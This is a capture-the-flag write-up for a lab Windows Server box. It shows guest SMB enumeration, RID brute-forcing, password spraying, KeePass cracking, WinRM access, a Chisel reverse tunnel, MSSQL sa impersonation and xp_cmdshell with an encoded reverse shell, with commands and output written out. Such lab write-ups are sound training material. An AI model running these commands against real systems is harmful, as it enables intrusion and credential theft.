

![New-Hire-01](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-01.png)

> [!INFO] 🎯 Target Profile
>
> | Field | Value |
> | --- | --- |
> | **Platform** | Hack Smarter / CTF Lab |
> | **OS** | Windows Server 2022 — Build 20348 |
> | **Hostname** | `WIN-0MTGMLVOBBO` |
> | **Target IP** | `10.0.19.81` |
> | **Difficulty** | Medium |
> | **Domain** | None — workgroup-joined, no Active Directory |
> | **Outcome** | User shell as `fred.green` → service account `sysadmin` via MSSQL; `Administrator` credential recovered but never validated |

## 📑 Contents

- [[#Objective]]
-  [[#1. Initial Reconnaissance]]
- [[#2. SMB Guest Authentication]]
- [[#3. SMB Share Enumeration]]
- [[#4. HR Share Investigation]]
- [[#5. Username Enumeration via RID Brute-Force]]
- [[#6. Password Spraying — Round 1]]
- [[#7. IT Share Access]]
- [[#8. KeePass Database Extraction and Offline Cracking]]
- [[#9. Credential Discovery — fred.green]]
- [[#10. Password Spraying — Round 2]]
- [[#11. WinRM Initial Access]]
- [[#12. Post-Exploitation Enumeration]]
- [[#13. Internal MSSQL Discovery & Chisel Port Forwarding]]
- [[#14. MSSQL Enumeration and Login Impersonation]]
- [[#15. xp_cmdshell Command Execution]]
- [[#16. Local Credential Discovery — ssh.lnk]]
- [[#Attack Chain Summary]]
- [[#Lessons Learned]]
- [[#Related Notes]]
- [[#References]]

---
## ## Objective

> [!INFO] 🧭 The Box
>This lab is a hosted version of the OSCP-LK set. OSCP-LK is a set of machines in the style of the PEN 200 labs and exam to help you sharpen your enumeration, creative thinking and exploitation techniques. The machines were designed to be truly “OSCP like” even more than some machines in OSCP like lists.

---
## 1. Initial Reconnaissance

```bash
rustscan -a 10.0.19.81 --ulimit 5000 -- -sC -sV -oN nmap-tcp.txt
```

```text
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.

Open 10.0.19.81:139
Open 10.0.19.81:135
Open 10.0.19.81:445
Open 10.0.19.81:3389
Open 10.0.19.81:5985
Open 10.0.19.81:49669

PORT      STATE SERVICE       VERSION
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds?
3389/tcp  open  ms-wbt-server
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (WinRM)
49669/tcp open  msrpc

| rdp-ntlm-info:
|   Target_Name: WIN-0MTGMLVOBBO
|   NetBIOS_Domain_Name: WIN-0MTGMLVOBBO
|   Product_Version: 10.0.20348
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled but not required
```

No 389/88/53 — workgroup host, not a DC. RDP never came into play; the chain runs SMB → WinRM → pivoted MSSQL. Message signing not required is worth a report note (relay prereq) but unused here. Nothing hints at a database yet — that only shows up post-foothold ([[#13. Internal MSSQL Discovery & Chisel Port Forwarding|Section 13]]).

---

## 2. SMB Guest Authentication

No creds, so first check is always Guest/null auth:

```bash
nxc smb 10.0.19.81 -u 'Guest' -p ''
```

![New-Hire-02](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-02.png)

`[+] WIN-0MTGMLVOBBO\Guest:` — blank password works. This one login is what makes everything else possible without touching RDP.

```bash
nxc smb 10.0.19.81 -u 'Guest' -p '' --generate-hosts-file host
```

![New-Hire-03](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-03.png)

---

## 3. SMB Share Enumeration

```bash
nxc smb 10.0.19.81 -u 'Guest' -p '' --shares
```

![New-Hire-04](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-04.png)

| Share  | Guest | Remark                   |
| ------ | ----- | ------------------------ |
| **HR** | READ  |                          |
| IT     | —     | listed, not readable yet |
| IPC$   | READ  |                          |

`HR` is readable now, `IT` comes back once I have a real account ([[#7. IT Share Access|Section 7]]).

---

## 4. HR Share Investigation

```bash
nxc smb 10.0.19.81 -u 'Guest' -p '' -M spider_plus -o DOWNLOAD_FLAG=True OUTPUT_FOLDER=.
```

![New-Hire-05](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-05.png)

`New_Employees.pdf` — new-hire batch (Tim Torner, Jose Castillo, + 2 others), signed Lynda Smith, HR.

![New-Hire-06](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-06.png)

`employees.eml` is the one that matters — Fred Green to Lynda Smith confirming the temp password:

![New-Hire-07](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-07.png)

> [!QUOTE] 📧 `employees.eml`
> **From:** Fred Green `<fred.green@megacorp.com>`
> **To:** Lynda Smith `<lynda.smith@megacorp.com>`
> **Subject:** Employees
>
> Accounts for new employees have been set up, temporary password is `MegaCorp2026!`
>
> They will have to change the password once they login.

One file, two wins: the password for [[#6. Password Spraying — Round 1|Section 6]], and the `firstname.lastname` convention that IDs an otherwise anonymous vault entry later ([[#10. Password Spraying — Round 2|Section 10]]). The PDF/doc didn't lead anywhere, skipped.

---

## 5. Username Enumeration via RID Brute-Force

A temp password is only useful against real names, and Guest can still walk RIDs here:

```bash
nxc smb 10.0.19.81 -u 'Guest' -p '' --rid-brute | tee rid-brute.txt
```

![New-Hire-08](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-08.png)

```text
1000: tim.torner
1001: jose.castillo
1002: fred.green
1003: SQLServer2005SQLBrowserUser$WIN-0MTGMLVOBBO (SidTypeAlias)
1005: sysadmin
```

`tim.torner`/`jose.castillo` match the PDF, `fred.green` matches the email sender. `sysadmin` doesn't show up anywhere yet — it's the SQL service account, surfaces in [[#15. xp_cmdshell Command Execution|Section 15]]. The SQL Browser alias is the first hint a SQL instance exists, despite no SQL port externally.

Reduce the output to a bare username list:

```bash
grep 'SidTypeUser' rid-brute.txt | awk -F'\\' '{print $2}' | awk '{print $1}' | tee users.txt
```

![New-Hire-09](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-09.png)

---

## 6. Password Spraying — Round 1

```bash
nxc smb 10.0.19.81 -u users.txt -p 'MegaCorp2026!' --continue-on-success
```

![New-Hire-10](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-10.png)

```text
[+] DefaultAccount:MegaCorp2026! (Guest)       ← rejected, fell back to anon
[+] WDAGUtilityAccount:MegaCorp2026! (Guest)   ← same
[+] tim.torner:MegaCorp2026!                   ← real hit
[+] jose.castillo:MegaCorp2026!                ← real hit
```

`(Guest)` means the password failed, not succeeded — only `tim.torner`/`jose.castillo` genuinely authenticated.

---

## 7. IT Share Access

```bash
nxc smb 10.0.19.81 -u 'tim.torner' -p 'MegaCorp2026!' --shares
```

![New-Hire-11](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-11.png)

`IT` now reads. Connect:

```bash
smbclient //10.0.19.81/IT -U 'WIN-0MTGMLVOBBO/tim.torner'
```

![New-Hire-12](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-12.png)

Mostly install guides/utilities. `Database.kdb` is the one to pull — KeePass **1.x** format (not `.kdbx`), worth cracking regardless of who left it there.

---

## 8. KeePass Database Extraction and Offline Cracking

```bash
keepass2john Database.kdb > hash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

![New-Hire-13](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-13.png)

```text
Cost 1 (t (rounds)) is 600000 for all loaded hashes
princess         (Database.kdb)
```

600K KDF rounds, still falls to rockyou in seconds. Vault entries recovered: **"Fred Green"** → `7ERRI9Q0YEfvJYF` (no username), plus `testaccount`/`legacyadmin` (unused, don't match any account).

---

## 9. Credential Discovery — fred.green

The "Fred Green" entry is the one to test first — same name as the email sender, and the RID walk already confirmed a matching `fred.green` account. No username in the vault, but HR share + RID list together supply it.

![New-Hire-14](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-14.png)

---

## 10. Password Spraying — Round 2

```bash
nxc smb 10.0.19.81 -u users.txt -p '7ERRI9Q0YEfvJYF' --continue-on-success
```

![New-Hire-15](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-15.png)

```text
[+] fred.green:7ERRI9Q0YEfvJYF
```

Confirmed. `legacyadmin`/`testaccount` don't match anything on the box — dead ends.

> [!SUCCESS] 🔑 Credentials recovered so far
>
> | Account | Password | Source |
> | --- | --- | --- |
> | `tim.torner` | `MegaCorp2026!` | HR onboarding email (`employees.eml`) |
> | `jose.castillo` | `MegaCorp2026!` | HR onboarding email (`employees.eml`) |
> | `fred.green` | `7ERRI9Q0YEfvJYF` | KeePass vault entry "Fred Green" (`IT` share) |
> | *(unused)* `testaccount` | `noodlebooger90000` | KeePass vault |
> | *(unused)* `legacyadmin` | `hrCrazh5zKagLPQiD6wM` | KeePass vault |

---

## 11. WinRM Initial Access

`fred.green` is the one that has WinRM, not just SMB:

```bash
evil-winrm -i 10.0.19.81 -u fred.green -p 7ERRI9Q0YEfvJYF
```

![New-Hire-16](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-16.png)

`whoami /priv` comes back empty — no `SeImpersonatePrivilege`, nothing to abuse locally. Shell exists purely via **Remote Management Users** membership. Escalation has to come from something the box runs, not this token.

---

## 12. Post-Exploitation Enumeration

```powershell
netstat -ano | findstr LISTENING
```

![New-Hire-17](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-17.png)

**1433 (MSSQL)** never appeared externally. Combined with the SQL Browser alias from Section 5 — internal-only SQL instance, firewalled from outside.

---

## 13. Internal MSSQL Discovery & Chisel Port Forwarding

```bash
# attacker
chisel server -p 8000 --reverse
```

![New-Hire-18](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-18.png)

```powershell
# target, over the existing WinRM session
./chisel.exe client 10.200.136.70:8000 R:1433:127.0.0.1:1433
```

![New-Hire-19](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-19.png)

`127.0.0.1:1433` on my box now reaches the target's internal SQL instance. No firewall rule touched, just outbound traffic from the target.

---

## 14. MSSQL Enumeration and Login Impersonation

```bash
impacket-mssqlclient 'fred.green:7ERRI9Q0YEfvJYF'@127.0.0.1 -port 1433 -windows-auth
```

![New-Hire-20](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-20.png)

```text
SQL (WIN-0MTGMLVOBBO\fred.green  guest@master)> enum_impersonate
LOGIN  master  IMPERSONATE  GRANT  WIN-0MTGMLVOBBO\fred.green  sa
```

Not an exploit — a permission. `fred.green` is `guest` on `master` but holds `IMPERSONATE` on `sa`. `EXECUTE AS LOGIN` lets me assume the most privileged login on the instance.

---

## 15. xp_cmdshell Command Execution

```sql
exec_as_login sa
enable_xp_cmdshell
xp_cmdshell whoami
```

![New-Hire-21](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-21.png)

```text
output: win-0mtgmlvobbo\sysadmin
```

Note: this `sysadmin` is the **local Windows account** the SQL service runs as — not the SQL `sa`/sysadmin role. Same name, matches the RID brute-force hit from Section 5.

For an interactive shell instead of one-shot execution:

```sql
xp_cmdshell powershell -e <base64-encoded reverse shell payload>
```

![New-Hire-22](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-22.png) ![New-Hire-23](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-23.png)

```text
connect to [10.200.136.70] from (UNKNOWN) [10.0.19.81] 50004
whoami
win-0mtgmlvobbo\sysadmin
```

Interactive shell as `sysadmin`, purely via the SQL impersonation chain — no priv-esc exploit, just a permission that was granted on purpose.

---

## 16. Local Credential Discovery — ssh.lnk

```powershell
cd Documents
ls
```

```text
5/22/2026  9:32 AM     1500 ssh.lnk
```

`.lnk` files store their target + arguments as plaintext inside an otherwise binary structure — `type`-ing it raw can leak the exact command:

```powershell
type ssh.lnk
```

![New-Hire-24](https://objectstorage.ap-mumbai-1.oraclecloud.com/n/bmliowvbzrso/b/ravansec-bucket/o/writeups/hacksmarter/New-Hire-24.png)

```text
C:\Windows\System32\OpenSSH\ssh.exe admin@10.0.0.1 -p RRxcgEJSpZPnQAR90
```

`-p` is being used to smuggle a password, not its real job (sets the **port**). Candidate value: `RRxcgEJSpZPnQAR90` — reads as the local `Administrator` password, matching `admin@10.0.0.1`.

> **This is where my notes stop.** Identified but never tested against `Administrator`.

---

## Attack Chain Summary

```text
Guest SMB (null auth)
├─ HR share → New_Employees.pdf + employees.eml → temp password: MegaCorp2026!
├─ RID brute-force → full account list
└─ Spray #1 → tim.torner / jose.castillo
   └─ IT share → Database.kdb (KeePass 1.x)
      └─ cracked (princess) → "Fred Green" entry: 7ERRI9Q0YEfvJYF
         └─ Spray #2 → fred.green (WinRM)
            └─ netstat → internal MSSQL (1433)
               └─ Chisel reverse tunnel
                  └─ IMPERSONATE sa → xp_cmdshell → sysadmin shell
                     └─ ssh.lnk → candidate Administrator password (untested)
```

---

## Lessons Learned

- **Guest/null SMB + RID-cycling** gave the full account list with zero creds — check this first, every time, on a workgroup host.
- **Read every file on a readable share.** The whole chain started in a PDF and an `.eml`, not a vuln.
- **`(Guest)` in spray output = rejected**, not a hit — confirm manually before trusting `[+]`.
- **KDF rounds ≠ a password policy** if the master password is weak.
- **A credential with no username is half a credential** — cross-reference other sources (HR email's naming convention) to use it.
- **Scan from the inside once you have a shell** — `netstat -ano` found a service (1433) the external scan never saw.
- **`xp_cmdshell` runs as the service account**, not `sa` — know the SQL service identity before reading `whoami`.
- **Shortcut arguments are a credential store** — `type` a `.lnk` is a free check.
- **Reverse tunnels reach internal-only services** without touching the firewall.

---

## References

- [RustScan (GitHub)](https://github.com/bee-san/RustScan)
- [NetExec (GitHub)](https://github.com/Pennyw0rth/NetExec)
- [Impacket - mssqlclient.py](https://github.com/fortra/impacket)
- [Chisel (GitHub)](https://github.com/jpillora/chisel)
- [John the Ripper](https://www.openwall.com/john/)
- [KeePassXC documentation](https://keepassxc.org/docs/)

---

**🏷️ Tags:** `lab` `ctf` `windows`

---
